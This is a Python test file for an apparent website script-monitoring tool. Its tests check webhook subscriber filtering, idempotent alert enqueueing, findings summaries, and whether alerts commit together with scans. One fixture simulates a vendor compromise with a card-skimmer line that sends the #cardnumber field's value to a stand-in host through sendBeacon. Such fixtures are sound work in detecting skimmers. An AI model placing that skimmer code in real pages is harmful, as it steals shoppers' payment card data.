from __future__ import annotations

import uuid
from datetime import UTC, datetime

from sqlalchemy import func, select
from sqlalchemy.ext.asyncio import AsyncSession

from script_sentinel import outbox, scanner, sites, webhooks
from script_sentinel.db import make_engine, make_sessionmaker
from script_sentinel.db.models import (
    EventKind,
    Finding,
    FindingStatus,
    OutboxEvent,
    Scan,
    ScanStatus,
    ScanTrigger,
    Severity,
    Site,
    Webhook,
    WebhookDelivery,
)
from script_sentinel.fetch import PageFetcher
from tests.conftest import FixtureSite

T0 = datetime(2026, 11, 30, 9, 0, tzinfo=UTC)


async def _shop(session: AsyncSession, name: str = "shop") -> Site:
    return await sites.create_site(
        session, name=name, allowed_origins=[f"https://{name}.test"], scan_interval_hours=24
    )


async def test_subscribers_filter_by_site_kind_severity_and_state(session: AsyncSession) -> None:
    shop = await _shop(session)
    blog = await _shop(session, "blog")
    await webhooks.create_webhook(session, name="all", url="https://h.test/1")
    await webhooks.create_webhook(
        session, name="shop-only", url="https://h.test/2", site_name="shop"
    )
    await webhooks.create_webhook(
        session, name="failures", url="https://h.test/3", events=["scan.failed"]
    )
    await webhooks.create_webhook(
        session, name="critical", url="https://h.test/4", min_severity=Severity.CRITICAL
    )
    await webhooks.create_webhook(session, name="off", url="https://h.test/5")
    await webhooks.update_webhook(session, "off", enabled=False)

    def names(hooks: list[Webhook]) -> list[str]:
        return [h.name for h in hooks]

    found = await outbox.subscribers(session, shop.id, EventKind.FINDINGS_RAISED, Severity.HIGH)
    assert names(found) == ["all", "shop-only"]
    found = await outbox.subscribers(session, blog.id, EventKind.FINDINGS_RAISED, Severity.HIGH)
    assert names(found) == ["all"]
    found = await outbox.subscribers(session, blog.id, EventKind.SCAN_FAILED, Severity.HIGH)
    assert names(found) == ["all", "failures"]
    found = await outbox.subscribers(session, shop.id, EventKind.FINDINGS_RAISED, Severity.CRITICAL)
    assert names(found) == ["all", "critical", "shop-only"]
    # A recovery reaches whoever subscribes to it, whatever its minimum severity.
    found = await outbox.subscribers(session, shop.id, EventKind.SCAN_RECOVERED, Severity.INFO)
    assert names(found) == ["all", "critical", "shop-only"]
    # Below every webhook's default (medium).
    assert await outbox.subscribers(session, shop.id, EventKind.FINDINGS_RAISED, Severity.LOW) == []
    # Events without a site only reach webhooks for every site.
    found = await outbox.subscribers(session, None, EventKind.SCAN_FAILED, Severity.HIGH)
    assert names(found) == ["all", "failures"]


async def test_enqueue_is_idempotent_by_key(session: AsyncSession) -> None:
    shop = await _shop(session)
    await webhooks.create_webhook(session, name="all", url="https://h.test/1")
    args = {
        "site": shop,
        "kind": EventKind.SCAN_FAILED,
        "severity": Severity.HIGH,
        "dedupe_key": "same",
        "summary": "s" * 600,
        "data": {"n": 1},
        "clock": lambda: T0,
    }
    first = await outbox.enqueue(session, **args)  # type: ignore[arg-type]
    again = await outbox.enqueue(session, **args)  # type: ignore[arg-type]
    assert again.id == first.id
    assert len(first.summary) == 512
    assert first.data == {"site": "shop", "n": 1}
    assert first.created_at == T0
    assert await session.scalar(select(func.count()).select_from(WebhookDelivery)) == 1
    assert await outbox.delivery_counts(session, [first.id, uuid.uuid4()]) == {first.id: 1}
    assert await outbox.delivery_counts(session, []) == {}


def _finding(scan: Scan, severity: Severity, locator: str, kind: str = "script.changed") -> Finding:
    return Finding(
        id=uuid.uuid4(),
        site_id=scan.site_id,
        scan_id=scan.id,
        locator=locator,
        kind=kind,
        severity=severity,
        status=FindingStatus.OPEN,
        title=f"about {locator}",
        detail={},
    )


async def test_findings_raised_summarizes_a_scan(session: AsyncSession) -> None:
    shop = await _shop(session)
    scan = Scan(
        id=uuid.uuid4(), site_id=shop.id, status=ScanStatus.PARTIAL, trigger=ScanTrigger.API
    )
    assert await outbox.findings_raised(session, shop, scan, []) is None
    raised = [
        _finding(scan, Severity.LOW, "b"),
        _finding(scan, Severity.CRITICAL, "z"),
        _finding(scan, Severity.LOW, "a"),
        *[_finding(scan, Severity.INFO, f"i{n:02}", "script.reformatted") for n in range(25)],
    ]
    event = await outbox.findings_raised(session, shop, scan, raised, clock=lambda: T0)
    assert event is not None
    assert event.kind is EventKind.FINDINGS_RAISED
    assert event.severity is Severity.CRITICAL
    assert event.dedupe_key == f"findings.raised:{scan.id}"
    assert event.summary == "28 new findings on shop (worst: critical)"
    assert event.data["counts"] == {"critical": 1, "low": 2, "info": 25}
    assert event.data["total"] == 28
    assert (event.data["scan_status"], event.data["trigger"]) == ("partial", "api")
    listed = event.data["findings"]
    assert len(listed) == outbox.MAX_LISTED_FINDINGS
    assert [f["locator"] for f in listed[:4]] == ["z", "a", "b", "i00"]
    one = await outbox.findings_raised(
        session,
        shop,
        Scan(
            id=uuid.uuid4(), site_id=shop.id, status=ScanStatus.COMPLETED, trigger=ScanTrigger.CLI
        ),
        [_finding(scan, Severity.HIGH, "x")],
    )
    assert one is not None
    assert one.summary == "1 new finding on shop (worst: high)"


async def test_list_events(session: AsyncSession) -> None:
    shop = await _shop(session)
    blog = await _shop(session, "blog")
    for n, (site, kind) in enumerate(
        [
            (shop, EventKind.SCAN_FAILED),
            (blog, EventKind.SCAN_FAILED),
            (shop, EventKind.SCAN_RECOVERED),
        ]
    ):
        await outbox.enqueue(
            session,
            site=site,
            kind=kind,
            severity=Severity.HIGH,
            dedupe_key=str(n),
            summary=str(n),
            data={},
            clock=lambda n=n: datetime(2026, 11, 30, n, tzinfo=UTC),  # type: ignore[misc]
        )
    assert [e.summary for e in await outbox.list_events(session)] == ["2", "1", "0"]
    assert [e.summary for e in await outbox.list_events(session, shop.id)] == ["2", "0"]
    assert [
        e.summary for e in await outbox.list_events(session, kind=EventKind.SCAN_FAILED, limit=1)
    ] == ["1"]


async def test_a_scan_queues_its_alert_in_its_own_transaction(
    database_url: str, fixture_site: FixtureSite, cdn: FixtureSite
) -> None:
    """Committed with the scan, or not at all: the outbox pattern."""
    cdn.set("/w.js", "window.w = 1;", content_type="text/javascript")
    fixture_site.page("/", f'<html><script src="{cdn.url("/w.js")}"></script></html>')
    engine = make_engine(database_url)
    maker = make_sessionmaker(engine)
    try:
        async with maker() as session, session.begin():
            await sites.create_site(
                session, name="shop", allowed_origins=[fixture_site.origin], scan_interval_hours=24
            )
            await sites.add_page(session, "shop", url=fixture_site.url("/"))
            await webhooks.create_webhook(
                session, name="ops", url="https://h.test/", min_severity=Severity.INFO
            )

        async def scan(session: AsyncSession) -> Scan:
            async with PageFetcher() as fetcher:
                return await scanner.scan_site(session, "shop", fetcher, trigger=ScanTrigger.CLI)

        async with maker() as session, session.begin():
            await scan(session)  # the baseline: nothing to report
        # The vendor ships a skimmer; the scan that sees it is rolled back.
        cdn.set(
            "/w.js",
            'window.w = 1; navigator.sendBeacon("https://collect.skim.test/b", '
            'document.querySelector("#cardnumber").value);',
            content_type="text/javascript",
        )
        async with maker() as session:
            await session.begin()
            rolled = await scan(session)
            assert rolled.findings_new == 1
            await session.rollback()
        async with maker() as session:
            assert await session.scalar(select(func.count()).select_from(OutboxEvent)) == 0
        # Committed: the alert and its delivery are there.
        async with maker() as session, session.begin():
            committed = await scan(session)
        async with maker() as session:
            (event,) = await session.scalars(select(OutboxEvent))
            assert event.data["scan_id"] == str(committed.id)
            assert event.severity is Severity.HIGH
            assert await session.scalar(select(func.count()).select_from(WebhookDelivery)) == 1
    finally:
        await engine.dispose()
